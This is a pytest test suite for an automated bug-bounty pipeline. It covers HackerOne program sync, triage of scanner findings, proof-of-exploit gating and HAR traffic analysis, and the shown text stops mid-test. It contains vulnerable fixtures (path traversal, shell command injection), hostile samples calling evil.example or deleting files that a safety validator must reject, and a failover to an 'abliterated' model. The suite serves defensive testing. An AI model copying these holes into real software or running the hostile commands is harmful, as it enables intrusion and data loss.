"""Comprehensive E2E regression tests covering all 6 Bounty ROI & PoE Draft Pipeline phases."""

from __future__ import annotations

from datetime import UTC, datetime, timedelta
import json
from pathlib import Path
import shutil
import subprocess
from typing import Any
from unittest.mock import MagicMock

import httpx
import pytest


def test_phase1_authenticated_h1_api_sync_and_ttl(tmp_path: Path) -> None:
    from engine.hackerone_porter import HackerOneApiClient, sync_authenticated_h1_programs_to_db
    from engine.program_eligibility_db import ProgramEligibilityDB

    db = ProgramEligibilityDB(db_path=tmp_path / "elig.sqlite3")
    client = HackerOneApiClient(username="researcher", api_token="tok_dummy")

    calls: list[str] = []

    def _fake_req(path: str, *, max_retries: int = 2) -> dict[str, Any]:
        calls.append(path)
        if path.startswith("hackers/programs?"):
            return {
                "data": [
                    {
                        "attributes": {
                            "handle": "acme_paid",
                            "submission_state": "open",
                            "offers_bounties": True,
                            "response_efficiency_percentage": 96,
                            "maximum_bounty": 10000,
                            "minimum_signal": 0.0,
                            "resolved_report_count": 120,
                        }
                    },
                    {
                        "attributes": {
                            "handle": "high_signal_only",
                            "submission_state": "open",
                            "offers_bounties": True,
                            "response_efficiency_percentage": 99,
                            "maximum_bounty": 25000,
                            "minimum_signal": 7.0,
                        }
                    },
                    {
                        "attributes": {
                            "handle": "paused_prog",
                            "submission_state": "paused",
                            "offers_bounties": True,
                            "response_efficiency_percentage": 90,
                        }
                    },
                    {
                        "attributes": {
                            "handle": "web_only_paid",
                            "submission_state": "open",
                            "offers_bounties": True,
                            "response_efficiency_percentage": 94,
                            "maximum_bounty": 5000,
                            "minimum_signal": 0.0,
                        }
                    },
                ],
                "links": {},
            }
        if path.startswith("hackers/programs/web_only_paid/structured_scopes"):
            return {
                "data": [
                    {
                        "attributes": {
                            "asset_identifier": "app.acme.example",
                            "asset_type": "URL",
                            "eligible_for_submission": True,
                            "eligible_for_bounty": True,
                        }
                    }
                ],
                "links": {},
            }
        if path.startswith("hackers/programs/acme_paid/structured_scopes"):
            return {
                "data": [
                    {
                        "attributes": {
                            "asset_identifier": "https://github.com/acme-sec/core-gateway",
                            "asset_type": "SOURCE_CODE",
                            "eligible_for_submission": True,
                            "eligible_for_bounty": True,
                        }
                    },
                    {
                        "attributes": {
                            "asset_identifier": "https://github.com/acme-sec/ineligible-docs",
                            "asset_type": "SOURCE_CODE",
                            "eligible_for_submission": False,
                            "eligible_for_bounty": False,
                        }
                    },
                    {
                        "attributes": {
                            "asset_identifier": "api.acme-bounty.example",
                            "asset_type": "API",
                            "eligible_for_submission": True,
                            "eligible_for_bounty": True,
                        }
                    },
                ],
                "links": {},
            }
        raise AssertionError(f"Unexpected API path: {path}")

    client._request_json_with_backoff = _fake_req  # type: ignore[method-assign]

    res1 = sync_authenticated_h1_programs_to_db(
        eligibility_db=db,
        limit=25,
        scope_ttl_hours=24.0,
        client=client,
    )
    assert res1["status"] == "ok"
    assert res1["programs_fetched"] == 4
    assert res1["unlocked_paid_count"] == 2
    assert res1["scopes_fetched"] == 2
    assert res1["repos_discovered"] == 1
    assert res1["handles_with_repos"] == ["acme_paid"]

    web_rec = db.get("web_only_paid")
    assert web_rec is not None
    assert web_rec.in_scope_repos == ()
    assert "app.acme.example" in web_rec.in_scope_assets

    rec = db.get("acme_paid")
    assert rec is not None
    assert rec.status == "UNLOCKED"
    assert rec.offers_bounties is True
    assert "https://github.com/acme-sec/core-gateway" in rec.in_scope_repos
    assert all("ineligible-docs" not in r for r in rec.in_scope_repos)
    assert "api.acme-bounty.example" in rec.in_scope_assets

    sig_rec = db.get("high_signal_only")
    assert sig_rec is not None and sig_rec.status == "BLOCKED_SIGNAL"
    paused_rec = db.get("paused_prog")
    assert paused_rec is not None and paused_rec.status == "PAUSED"

    # Second run inside 24h TTL must skip structured_scopes re-fetch
    calls.clear()
    res2 = sync_authenticated_h1_programs_to_db(
        eligibility_db=db,
        limit=25,
        scope_ttl_hours=24.0,
        client=client,
    )
    assert res2["status"] == "ok"
    assert res2["scopes_fetched"] == 0
    assert not any("structured_scopes" in c for c in calls)


def test_phase1_deprioritized_only_starvation_and_paid_replenish_priority(tmp_path: Path) -> None:
    from engine.program_eligibility_db import ProgramEligibilityDB
    from engine.queue_replenisher import QueueStarvationReplenisher, assess_queue_starvation

    starv = assess_queue_starvation(
        [{"program": "vercel", "target": "vercel/next.js", "fast_ooda_status": "ok"}],
        har_hunted_count=0,
        target_programs=["vercel"],
        non_deprioritized_remaining=0,
    )
    assert starv.starvation_detected is True
    assert starv.low_roi_starvation is True
    assert starv.reason == "only_deprioritized_programs_remaining"

    # If non-deprioritized targets remain, fresh vercel audit does NOT trigger starvation
    not_starved = assess_queue_starvation(
        [{"program": "vercel", "target": "vercel/next.js", "fast_ooda_status": "ok"}],
        har_hunted_count=0,
        target_programs=["vercel"],
        non_deprioritized_remaining=2,
    )
    assert not_starved.starvation_detected is False
    assert not_starved.low_roi_starvation is False

    # Paid offers_bounties=True non-deprioritized repo outranks VDP org feed at signal_score=1.0
    db = ProgramEligibilityDB(db_path=tmp_path / "elig_rank.sqlite3")
    db.upsert(
        "acme_paid",
        "UNLOCKED",
        offers_bounties=True,
        is_vdp=False,
        bounty_max_usd=15000,
        response_efficiency_pct=96.0,
        in_scope_repos=["https://github.com/acme-sec/core-gateway"],
    )
    db.upsert(
        "aws_vdp",
        "UNLOCKED",
        offers_bounties=False,
        is_vdp=True,
        bounty_max_usd=0,
        response_efficiency_pct=90.0,
    )
    db.upsert(
        "ibm",
        "UNLOCKED",
        offers_bounties=False,
        is_vdp=True,
        bounty_max_usd=0,
        response_efficiency_pct=90.0,
    )

    def _fake_github_org(org: str, per_page: int = 20) -> list[dict[str, Any]]:
        if org == "aws":
            return [
                {
                    "full_name": "aws/vdp-helper",
                    "stargazers_count": 15,
                    "watchers_count": 3,
                    "pushed_at": datetime.now(UTC).isoformat(),
                    "language": "Python",
                    "size": 1024,
                    "description": "AWS helper tool",
                }
            ]
        return []

    replenisher = QueueStarvationReplenisher(
        eligibility_db=db,
        github_org_fetcher=_fake_github_org,
        free_ram_probe=lambda: 4.5,
    )
    cands, _alloc = replenisher.discover_candidates(
        signal_score=1.0,
        offline=False,
        dry_run=False,
        max_orgs_to_query=6,
    )
    assert len(cands) >= 2
    assert cands[0].program == "acme_paid"
    assert cands[0].repo_slug == "acme-sec/core-gateway"


def test_phase1_autonomous_hunt_helpers_creds_and_expiring_invites(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    import scripts.autonomous_hunt as ah

    fake_root = tmp_path / "rfchunt_fake"
    fake_root.mkdir()
    monkeypatch.setattr(ah, "RFCHUNT_ROOT", fake_root)
    assert ah._has_h1_api_credentials({}) is False
    assert ah._has_h1_api_credentials({"H1_USERNAME": "u", "H1_API_TOKEN": "t"}) is True

    (fake_root / ".env.local").write_text(
        'HACKERONE_API_USERNAME="user_local"\nHACKERONE_API_TOKEN="tok_local"\n',
        encoding="utf-8",
    )
    assert ah._has_h1_api_credentials({}) is True

    now = datetime(2026, 12, 19, 12, 0, 0, tzinfo=UTC)
    expiring = ah._find_expiring_private_invites(
        [
            {"program_handle": "soon_prog", "expires_at": (now + timedelta(days=3)).isoformat(), "status": "pending_review"},
            {"program_handle": "later_prog", "expires_at": (now + timedelta(days=14)).isoformat(), "status": "pending_review"},
            {"program_handle": "accepted_prog", "expires_at": (now + timedelta(days=2)).isoformat(), "status": "accepted"},
        ],
        within_days=7,
        now=now,
    )
    assert [x["program_handle"] for x in expiring] == ["soon_prog"]


def test_phase2_changed_files_fast_ooda_and_stage3_poe_priority(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    import revenue_cli
    from engine.ensemble_orchestrator import EnsembleOrchestrator
    import scripts.autonomous_hunt as ah

    cf_file = tmp_path / "changed.json"
    cf_file.write_text(json.dumps({"changed_files": ["src/auth.py", "src/helper.py"]}), encoding="utf-8")

    parser = revenue_cli.build_parser()
    parsed = parser.parse_args(
        ["fast-ooda", "--target", str(tmp_path), "--changed-files-file", str(cf_file), "--no-llm", "--json"]
    )
    assert parsed.changed_files_file == str(cf_file)

    captured_ooda_kwargs: dict[str, Any] = {}

    def _fake_run_fast(self: Any, target: Any, **kwargs: Any) -> dict[str, Any]:
        captured_ooda_kwargs.update(kwargs)
        return {"status": "completed", "findings": [], "clusters": []}

    with monkeypatch.context() as m_ctx:
        m_ctx.setattr(EnsembleOrchestrator, "run_fast_parallel_ooda", _fake_run_fast)
        rc = revenue_cli.run_revenue_cli(
            ["fast-ooda", "--target", str(tmp_path), "--changed-files-file", str(cf_file), "--no-llm", "--json"]
        )
        assert rc == 0
        assert captured_ooda_kwargs["changed_files"] == ["src/auth.py", "src/helper.py"]

    # Verify EnsembleOrchestrator.run_fast_parallel_ooda prepends diff_stage1 with priority=0.98
    repo_dir = tmp_path / "mini_repo"
    (repo_dir / "src").mkdir(parents=True)
    (repo_dir / "src" / "auth.py").write_text("def check(x):\n    return x\n", encoding="utf-8")

    captured_seeds: list[dict[str, Any]] = []

    async def _fake_async(seed_intents: Any, **_kw: Any) -> dict[str, Any]:
        for s in seed_intents or ():
            captured_seeds.append(dict(s))
        return {"status": "completed", "intents_completed": len(captured_seeds), "facts": []}

    import engine.async_blackboard_runtime as abr

    monkeypatch.setattr(abr, "run_local_rfchunt_async", _fake_async)

    orch = EnsembleOrchestrator(
        program="acme_paid",
        embedded=True,
        enable_llm_verify=False,
        no_external_scanners=True,
    )
    orch.run_fast_parallel_ooda(
        repo_dir,
        program="acme_paid",
        blackboard_db=":memory:",
        changed_files=["src/auth.py"],
    )
    assert captured_seeds
    assert captured_seeds[0]["dedup_key"].endswith(":diff_stage1")
    assert captured_seeds[0]["priority"] == pytest.approx(0.98)
    assert captured_seeds[0]["payload"]["target_files"] == ["src/auth.py"]
    assert captured_seeds[0]["payload"]["is_fresh_diff"] is True

    # Stage 3.25 cluster hydration, noise filtering, and fresh_changed_files prioritization
    t_out = tmp_path / "target_out"
    (t_out / "ensemble_audit").mkdir(parents=True)
    ensemble_doc = {
        "clusters": [
            {
                "file_path": "_vendor/lib/bad.py",
                "line": 10,
                "severity": "CRITICAL",
                "engines": ["semgrep", "bandit"],
                "title": "Vendor noise",
            },
            {
                "file_path": ".git/packed-refs",
                "line": 1,
                "severity": "HIGH",
                "engines": ["semgrep", "bandit"],
                "title": "Git noise",
            },
            {
                "file_path": "src/compiled/bundle.js",
                "line": 5,
                "severity": "HIGH",
                "engines": ["semgrep", "aiscan"],
                "title": "Compiled noise",
            },
            {
                "file_path": "src/legacy.py",
                "line": 22,
                "severity": "HIGH",
                "engines": ["semgrep", "bandit"],
                "title": "Legacy command issue",
                "rule_id": "PY-CMD-1",
                "cwe": "CWE-78",
            },
            {
                "file_path": "src/new_pr.py",
                "line": 14,
                "severity": "HIGH",
                "engines": ["semgrep", "bandit"],
                "title": "Fresh PR path issue",
                "member_findings": [
                    {
                        "engine": "semgrep",
                        "rule_id": "PY-PATH-99",
                        "cwe": "CWE-22",
                        "function_name": "resolve_user_path",
                        "snippet": "os.path.join(root, user_path)",
                    }
                ],
            },
        ]
    }
    (t_out / "ensemble_audit" / "ensemble_report.json").write_text(json.dumps(ensemble_doc), encoding="utf-8")

    seen_candidates: list[dict[str, Any]] = []

    def _fake_escalate(candidates: list[dict[str, Any]], **_kw: Any) -> dict[str, Any]:
        seen_candidates.extend(candidates)
        return {"status": "completed", "evaluated_count": len(candidates), "promoted_runtime_count": 0, "refuted_fp_count": 0}

    import engine.fast_poe_escalator as fpe

    monkeypatch.setattr(fpe, "escalate_candidates_fast", _fake_escalate)
    rep = ah._run_stage3_poe_escalation(
        t_out,
        target_dir=repo_dir,
        env={},
        fresh_changed_files=["src/new_pr.py"],
    )
    assert rep["evaluated_count"] == 2
    assert [c["file_path"] for c in seen_candidates] == ["src/new_pr.py", "src/legacy.py"]
    assert seen_candidates[0]["rule_id"] == "PY-PATH-99"
    assert seen_candidates[0]["cwe"] == "CWE-22"
    assert seen_candidates[0]["function_name"] == "resolve_user_path"
    assert seen_candidates[0]["snippet"] == "os.path.join(root, user_path)"


def test_phase3_e2e_vulnerable_fixture_poe3_gate_and_draft_created(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from engine.fast_poe_escalator import escalate_candidates_fast
    from engine.local_triage_drafter import generate_local_triage_drafts
    from engine.poe_container_verifier import ContainerPOEVerifier, validate_generated_harness_safety
    from engine.taint_and_poc_gate import evaluate_taint_and_runtime_poc_gate

    # 1. Image fallback: python:3.12-slim selected when python:3.12-alpine absent
    verifier_img = ContainerPOEVerifier(docker_bin="docker")
    monkeypatch.setattr(
        verifier_img,
        "check_image_available",
        lambda img: (img == "python:3.12-slim", f"checked:{img}"),
    )
    ok_img, chosen_img, _info = verifier_img.resolve_available_image()
    assert ok_img is True
    assert chosen_img == "python:3.12-slim"

    # Force local sandbox mode without needing Docker daemon
    monkeypatch.setattr(ContainerPOEVerifier, "resolve_docker_bin", lambda self: None)
    monkeypatch.setattr(ContainerPOEVerifier, "check_docker_available", lambda self: (False, "docker_disabled_for_test"))

    # 2. Vulnerable fixture -> escalate_candidates_fast -> PROVEN_RUNTIME / poe_level==3 -> taint gate -> real draft created!
    vuln_repo = tmp_path / "vuln_repo"
    (vuln_repo / "src").mkdir(parents=True)
    (vuln_repo / "src" / "files.py").write_text(
        (
            "import os\n\n"
            "def resolve_user_path(base_dir: str, user_path: str) -> str:\n"
            "    return os.path.abspath(os.path.join(base_dir, user_path))\n\n"
            "def handle_download(request):\n"
            "    return resolve_user_path(request.args['root'], request.args['file'])\n"
        ),
        encoding="utf-8",
    )

    cand = {
        "finding_id": "VULN-PATH-001",
        "rule_id": "PY-PATH-TRAVERSAL",
        "cwe": "CWE-22",
        "severity": "HIGH",
        "title": "Path traversal via unvalidated user_path in resolve_user_path",
        "file_path": "src/files.py",
        "line": 4,
        "function_name": "resolve_user_path",
        "snippet": "os.path.abspath(os.path.join(base_dir, user_path))",
        "engines": ["semgrep", "bandit"],
        "evidence": "Untrusted HTTP request.args['file'] reaches os.path.join without containment check.",
        "taint_source": "request.args['file']",
        "vulnerable_mechanism": "path traversal via os.path.join without realpath containment",
        "sink_expression": "os.path.abspath(os.path.join(base_dir, user_path))",
    }

    poe_rep = escalate_candidates_fast(
        [cand],
        repo_path=vuln_repo,
        max_candidates=3,
        time_budget_sec=30.0,
        min_free_ram_gb=0.1,
        enable_proof_oracle=False,
        enable_behavioral_reproducer=False,
        enable_evidence_ladder=False,
        enable_llm_harness=False,
        free_ram_probe_fn=lambda: 8.0,
    )
    assert poe_rep.promoted_runtime_count == 1
    assert cand["epistemic_status"] == "PROVEN_RUNTIME"
    assert cand["poe_level"] == 3
    assert cand["poc_verified_runtime"] is True
    assert str(cand.get("poc_transcript") or "").strip()

    gate_res = evaluate_taint_and_runtime_poc_gate(cand, repo_path=vuln_repo)
    assert gate_res["passed"] is True, gate_res

    t_out = tmp_path / "cycle_vuln_out"
    (t_out / "ensemble_audit").mkdir(parents=True)
    (t_out / "ensemble_audit" / "ensemble_report.json").write_text(
        json.dumps({"clusters": [cand]}),
        encoding="utf-8",
    )
    drafts_dir = tmp_path / "local_drafts_vuln"
    ld_res = generate_local_triage_drafts(
        t_out,
        local_drafts_dir=drafts_dir,
        program="acme_paid",
        repo_name="acme-sec/core-gateway",
        target_dir=vuln_repo,
        cycle_id="test_vuln",
        require_taint_and_runtime_poc=True,
    )
    assert ld_res["created_count"] >= 1
    created_md = Path(ld_res["created_drafts"][0]["markdown_path"])
    assert created_md.is_file()
    assert "PROVEN_RUNTIME" in created_md.read_text(encoding="utf-8") or "CWE-22" in created_md.read_text(encoding="utf-8")

    # 3. Guarded fixture -> REFUTED -> 0 drafts created
    safe_repo = tmp_path / "safe_repo"
    (safe_repo / "src").mkdir(parents=True)
    (safe_repo / "src" / "files.py").write_text(
        (
            "import os\n\n"
            "def resolve_user_path(base_dir: str, user_path: str) -> str:\n"
            "    root = os.path.abspath(base_dir)\n"
            "    cand = os.path.abspath(os.path.join(root, user_path))\n"
            "    if not (cand == root or cand.startswith(root + os.sep)):\n"
            "        raise ValueError('blocked')\n"
            "    return cand\n\n"
            "def handle_download(request):\n"
            "    return resolve_user_path(request.args['root'], request.args['file'])\n"
        ),
        encoding="utf-8",
    )
    safe_cand = {
        "finding_id": "SAFE-PATH-001",
        "rule_id": "PY-PATH-TRAVERSAL",
        "cwe": "CWE-22",
        "severity": "HIGH",
        "title": "Path traversal check in guarded resolve_user_path",
        "file_path": "src/files.py",
        "line": 5,
        "function_name": "resolve_user_path",
        "snippet": "os.path.join(root, user_path)",
        "engines": ["semgrep", "bandit"],
        "taint_source": "request.args['file']",
        "vulnerable_mechanism": "path traversal",
        "sink_expression": "os.path.join(root, user_path)",
    }
    safe_rep = escalate_candidates_fast(
        [safe_cand],
        repo_path=safe_repo,
        max_candidates=3,
        time_budget_sec=30.0,
        min_free_ram_gb=0.1,
        enable_proof_oracle=False,
        enable_behavioral_reproducer=False,
        enable_evidence_ladder=False,
        enable_llm_harness=False,
        free_ram_probe_fn=lambda: 8.0,
    )
    assert safe_rep.refuted_fp_count == 1
    assert safe_cand["epistemic_status"] == "REFUTED"

    safe_t_out = tmp_path / "cycle_safe_out"
    (safe_t_out / "ensemble_audit").mkdir(parents=True)
    (safe_t_out / "ensemble_audit" / "ensemble_report.json").write_text(
        json.dumps({"clusters": [safe_cand]}),
        encoding="utf-8",
    )
    safe_ld_res = generate_local_triage_drafts(
        safe_t_out,
        local_drafts_dir=tmp_path / "local_drafts_safe",
        program="acme_paid",
        repo_name="acme-sec/core-gateway",
        target_dir=safe_repo,
        cycle_id="test_safe",
        require_taint_and_runtime_poc=True,
    )
    assert safe_ld_res["created_count"] == 0

    # 4. Node .mjs path-traversal fixture (when node is available on host)
    if shutil.which("node"):
        node_repo = tmp_path / "node_repo"
        (node_repo / "src").mkdir(parents=True)
        (node_repo / "src" / "files.mjs").write_text(
            (
                "import path from 'node:path';\n"
                "export function resolveUserPath(baseDir, userPath) {\n"
                "  return path.resolve(baseDir, userPath);\n"
                "}\n"
            ),
            encoding="utf-8",
        )
        node_verifier = ContainerPOEVerifier(
            allow_local_sandbox_fallback=True,
            enable_llm_harness=False,
            execution_timeout=15.0,
        )
        n_res = node_verifier.verify_finding(
            {
                "finding_id": "NODE-PATH-001",
                "cwe": "CWE-22",
                "severity": "HIGH",
                "title": "Path traversal in resolveUserPath",
                "file_path": "src/files.mjs",
                "line": 3,
                "function_name": "resolveUserPath",
            },
            repo_path=node_repo,
        )
        assert n_res.verified is True
        assert n_res.poe_level == 3

    # 5. Harness safety gate checks
    for bad_py in (
        "import requests\nrequests.get('https://evil.example')\n",
        "import shutil\nshutil.rmtree('/tmp/x')\n",
        "import winreg\nprint(winreg)\n",
        "import os\nos.system('curl https://evil.example')\n",
        "def broken(:\n  pass\n",
    ):
        ok_h, viols = validate_generated_harness_safety(bad_py, language="python")
        assert ok_h is False and len(viols) >= 1

    ok_js, js_viols = validate_generated_harness_safety('fetch("https://evil.example");', language="javascript")
    assert ok_js is False and len(js_viols) >= 1

    clean_py = (
        "import json\n"
        "def test_canary():\n"
        "    print('JSON: ' + json.dumps({'reproduced': True, 'guard_blocked': False, 'evidence': 'ok'}))\n"
        "test_canary()\n"
    )
    ok_clean, clean_viols = validate_generated_harness_safety(clean_py, language="python")
    assert ok_clean is True and clean_viols == []


def test_phase4_observed_har_runtime_promotion_and_redaction(tmp_path: Path) -> None:
    from engine.har_threat_hunter import HarThreatHunter, classify_observed_har_runtime_evidence
    from engine.taint_and_poc_gate import evaluate_taint_and_runtime_poc_gate

    raw_secret = "sk-ant-api03-1234567890abcdefghijklmnopqrstuvwxyz123456"
    har_doc = {
        "log": {
            "version": "1.2",
            "entries": [
                {
                    "request": {
                        "method": "GET",
                        "url": "https://api.acme-bounty.example/api/me",
                        "headers": [
                            {"name": "Origin", "value": "https://evil.example"},
                            {"name": "Cookie", "value": "session=supersecretcookie123"},
                        ],
                    },
                    "response": {
                        "status": 200,
                        "headers": [
                            {"name": "Access-Control-Allow-Origin", "value": "https://evil.example"},
                            {"name": "Access-Control-Allow-Credentials", "value": "true"},
                            {"name": "Content-Type", "value": "application/json"},
                        ],
                        "content": {
                            "mimeType": "application/json",
                            "text": json.dumps({"user": "alice", "anthropic_key": raw_secret}),
                        },
                    },
                },
                {
                    "request": {
                        "method": "GET",
                        "url": "https://thirdparty.other.example/api/me",
                        "headers": [
                            {"name": "Origin", "value": "https://evil.example"},
                            {"name": "Cookie", "value": "session=abc"},
                        ],
                    },
                    "response": {
                        "status": 200,
                        "headers": [
                            {"name": "Access-Control-Allow-Origin", "value": "https://evil.example"},
                            {"name": "Access-Control-Allow-Credentials", "value": "true"},
                        ],
                        "content": {"mimeType": "application/json", "text": "{}"},
                    },
                },
            ],
        }
    }

    hunter = HarThreatHunter(
        reports_dir=tmp_path / "har_reports",
        scan_profile="hackerone",
        program_meta={"handle": "acme_paid"},
        enable_rea=False,
        enable_llm=False,
    )
    res = hunter.analyze_har_dict(
        har_doc,
        write_reports=False,
        program="acme_paid",
        in_scope_hosts=["api.acme-bounty.example"],
    )
    findings = res["findings"]

    in_scope_cors = [
        f for f in findings if f.get("rule_id") == "HAR-CORS-REFLECTED-ORIGIN" and "acme-bounty.example" in str(f.get("url"))
    ]
    assert len(in_scope_cors) == 1
    assert in_scope_cors[0]["epistemic_status"] == "PROVEN_RUNTIME"
    assert in_scope_cors[0]["poe_level"] == 3
    assert "Access-Control-Allow-Credentials: true" in in_scope_cors[0]["poc_transcript"]
    assert "runtime_http_traffic_bound" in in_scope_cors[0]["independent_oracles"]
    cors_gate = evaluate_taint_and_runtime_poc_gate(in_scope_cors[0], repo_path=None)
    assert cors_gate["passed"] is True, cors_gate

    in_scope_secret = [
        f for f in findings if str(f.get("rule_id") or "").startswith("HAR-SECRET-") and "acme-bounty.example" in str(f.get("url"))
    ]
    assert len(in_scope_secret) >= 1
    assert in_scope_secret[0]["epistemic_status"] == "PROVEN_RUNTIME"
    assert in_scope_secret[0]["poe_level"] == 3
    assert raw_secret not in json.dumps(in_scope_secret[0])
    assert "runtime_http_traffic_bound" in in_scope_secret[0]["independent_oracles"]
    sec_gate = evaluate_taint_and_runtime_poc_gate(in_scope_secret[0], repo_path=None)
    assert sec_gate["passed"] is True, sec_gate

    oos_cors = [
        f for f in findings if f.get("rule_id") == "HAR-CORS-REFLECTED-ORIGIN" and "thirdparty.other.example" in str(f.get("url"))
    ]
    assert len(oos_cors) == 1
    assert oos_cors[0]["epistemic_status"] == "UNRESOLVED"

    # LLM_HEURISTIC & missing header findings stay UNRESOLVED
    llm_f = classify_observed_har_runtime_evidence(
        {
            "rule_id": "HAR-CORS-REFLECTED-ORIGIN",
            "evidence_lane": "LLM_HEURISTIC",
            "request_method": "GET",
            "url": "https://api.acme-bounty.example/api/me",
            "status_code": 200,
            "evidence": "GET https://api.acme-bounty.example/api/me\nHTTP 200",
        },
        program="acme_paid",
        in_scope_verified=True,
    )
    assert llm_f.get("epistemic_status") != "PROVEN_RUNTIME"
    hdr_f = classify_observed_har_runtime_evidence(
        {
            "rule_id": "HAR-HEADER-CSP",
            "request_method": "GET",
            "url": "https://api.acme-bounty.example/api/me",
            "status_code": 200,
            "evidence": "Missing CSP",
        },
        program="acme_paid",
        in_scope_verified=True,
    )
    assert hdr_f.get("epistemic_status") != "PROVEN_RUNTIME"


def test_phase5_cpu_ollama_timeout_num_ctx_and_8b_failover(monkeypatch: pytest.MonkeyPatch) -> None:
    import fusion_engine
    import ollama_manager

    monkeypatch.delenv("OLLAMA_TIMEOUT", raising=False)
    monkeypatch.setattr(ollama_manager, "get_runtime_system_resources", lambda: {"free_vram_mb": 0.0})
    assert fusion_engine._resolve_default_ollama_timeout() == 300.0

    monkeypatch.setattr(ollama_manager, "get_runtime_system_resources", lambda: {"free_vram_mb": 8192.0})
    assert fusion_engine._resolve_default_ollama_timeout() == 120.0

    monkeypatch.setenv("OLLAMA_TIMEOUT", "175")
    assert fusion_engine._resolve_default_ollama_timeout() == 175.0
    monkeypatch.delenv("OLLAMA_TIMEOUT", raising=False)

    monkeypatch.delenv("RFCHUNT_OLLAMA_NUM_CTX", raising=False)
    assert fusion_engine._resolve_ollama_num_ctx() == 4096
    monkeypatch.setenv("RFCHUNT_OLLAMA_NUM_CTX", "512")
    assert fusion_engine._resolve_ollama_num_ctx() == 2048
    monkeypatch.setenv("RFCHUNT_OLLAMA_NUM_CTX", "99999")
    assert fusion_engine._resolve_ollama_num_ctx() == 16384
    monkeypatch.setenv("RFCHUNT_OLLAMA_NUM_CTX", "8192")
    assert fusion_engine._resolve_ollama_num_ctx() == 8192

    # FusionArbiter._query_model sends options.num_ctx + think=False for glm-4.7,
    # and fails over to huihui_ai/foundation-sec-abliterated:8b on httpx.TimeoutException.
    arbiter = fusion_engine.FusionArbiter(force_ollama=True)
    arbiter.available_tags = ["glm-4.7-flash:latest", "huihui_ai/foundation-sec-abliterated:8b"]
    arbiter.free_vram_mb = 0.0

    ok_resp = MagicMock()
    ok_resp.status_code = 200
    ok_resp.json.return_value = {"message": {"content": '{"verdict": "ok"}'}}

    mock_client = MagicMock()
    mock_client.post.side_effect = [httpx.TimeoutException("read timeout"), ok_resp]
    arbiter.client = mock_client
    arbiter.ollama_client = mock_client

    out = arbiter._query_model("glm-4.7-flash:latest", "Check auth", "Return JSON")
    assert out == '{"verdict": "ok"}'
    assert mock_client.post.call_count == 2

    first_payload = mock_client.post.call_args_list[0].kwargs["json"]
    second_payload = mock_client.post.call_args_list[1].kwargs["json"]
    assert first_payload["model"] == "glm-4.7-flash:latest"
    assert first_payload["options"]["num_ctx"] == 8192
    assert first_payload["think"] is False
    assert second_payload["model"] == "huihui_ai/foundation-sec-abliterated:8b"


def test_phase6_strictly_local_high_signal_leads_isolated_from_h1(tmp_path: Path) -> None:
    from engine.local_leads_brief import (
        LOCAL_TRIAGE_HEADER,
        extract_high_signal_local_leads,
        write_local_high_signal_leads,
    )

    repo_dir = tmp_path / "lead_repo"
    (repo_dir / "src").mkdir(parents=True)
    (repo_dir / "src" / "router.py").write_text(
        (
            "import subprocess\n\n"
            "def run_tool(user_cmd: str) -> int:\n"
            "    return subprocess.call(user_cmd, shell=True)\n\n"
            "def api_handler(request):\n"
            "    return run_tool(request.args['cmd'])\n"
        ),
        encoding="utf-8",
    )
    (repo_dir / "src" / "const_only.py").write_text(
        (
            "import subprocess\n\n"
            "def run_fixed() -> int:\n"
            "    cmd = 'echo ok'\n"
            "    return subprocess.call(cmd, shell=True)\n"
        ),
        encoding="utf-8",
    )

    clusters = [
        # Valid multi-engine HIGH/CRITICAL leads (4 valid -> capped at 3)
        {
            "file_path": "src/router.py",
            "line": 4,
            "severity": "CRITICAL",
            "title": "Command injection via request.args['cmd']",
            "cwe": "CWE-78",
            "rule_id": "PY-CMD-1",
            "function_name": "run_tool",
            "engines": ["semgrep", "bandit"],
            "taint_source": "request.args['cmd']",
            "vulnerable_mechanism": "shell command injection via subprocess.call(shell=True)",
            "sink_expression": "subprocess.call(user_cmd, shell=True)",
        },
        {
            "file_path": "src/auth.py",
            "line": 12,
            "severity": "HIGH",
            "title": "Missing tenant check in order lookup",
            "cwe": "CWE-862",
            "rule_id": "AUTHZ-1",
            "engines": ["semgrep", "aiscan"],
            "taint_source": "request.args['order_id']",
            "vulnerable_mechanism": "authorization bypass",
            "sink_expression": "db.fetch_order(order_id)",
        },
        {
            "file_path": "src/upload.py",
            "line": 18,
            "severity": "HIGH",
            "title": "Path traversal in upload handler",
            "cwe": "CWE-22",
            "rule_id": "PATH-2",
            "engines": ["semgrep", "bandit"],
            "taint_source": "request.files['name']",
            "vulnerable_mechanism": "path traversal",
            "sink_expression": "open(dest_path, 'wb')",
        },
        {
            "file_path": "src/ssrf.py",
            "line": 30,
            "severity": "HIGH",
            "title": "SSRF in webhook fetcher",
            "cwe": "CWE-918",
            "rule_id": "SSRF-3",
            "engines": ["semgrep", "bandit"],
            "taint_source": "request.json['url']",
            "vulnerable_mechanism": "ssrf",
            "sink_expression": "requests.get(url)",
        },
        # Excluded noise items:
        {
            "file_path": ".github/workflows/ci.yml",
            "line": 5,
            "severity": "HIGH",
            "title": "Workflow hygiene",
            "cwe": "CWE-829",
            "rule_id": "ZIZMOR-PY-UNPINNED-USES",
            "engines": ["zizmor", "actionlint"],
        },
        {
            "file_path": "_vendor/dep/x.py",
            "line": 9,
            "severity": "CRITICAL",
            "title": "Vendor finding",
            "cwe": "CWE-78",
            "rule_id": "PY-CMD-V",
            "engines": ["semgrep", "bandit"],
        },
        {
            "file_path": "src/const_only.py",
            "line": 5,
            "severity": "CRITICAL",
            "title": "Hardcoded constant command",
            "cwe": "CWE-78",
            "rule_id": "PY-CMD-CONST",
            "engines": ["semgrep", "bandit"],
        },
        {
            "file_path": "src/single_eng.py",
            "line": 7,
            "severity": "CRITICAL",
            "title": "Single engine only",
            "cwe": "CWE-78",
            "rule_id": "PY-SINGLE",
            "engines": ["semgrep"],
        },
    ]

    ens_path = tmp_path / "ensemble_report.json"
    ens_path.write_text(json.dumps({"clusters": clusters}), encoding="utf-8")

    leads = extract_high_signal_local_leads(
        ens_path,
        repo_path=repo_dir,
        program="acme_paid",
        repo_slug="acme-sec/core-gateway",
        fresh_changed_files=["src/router.py"],
        max_leads=3,
    )
    assert len(leads) == 3
    assert leads[0]["file_path"] == "src/router.py"
    assert leads[0]["is_fresh_diff"] is True
    for forbidden in (".github/workflows/ci.yml", "_vendor/dep/x.py", "src/const_only.py", "src/single_eng.py"):
        assert all(ld["file_path"] != forbidden for ld in leads)

    out_root = tmp_path / "hunt_out"
    out_root.mkdir()
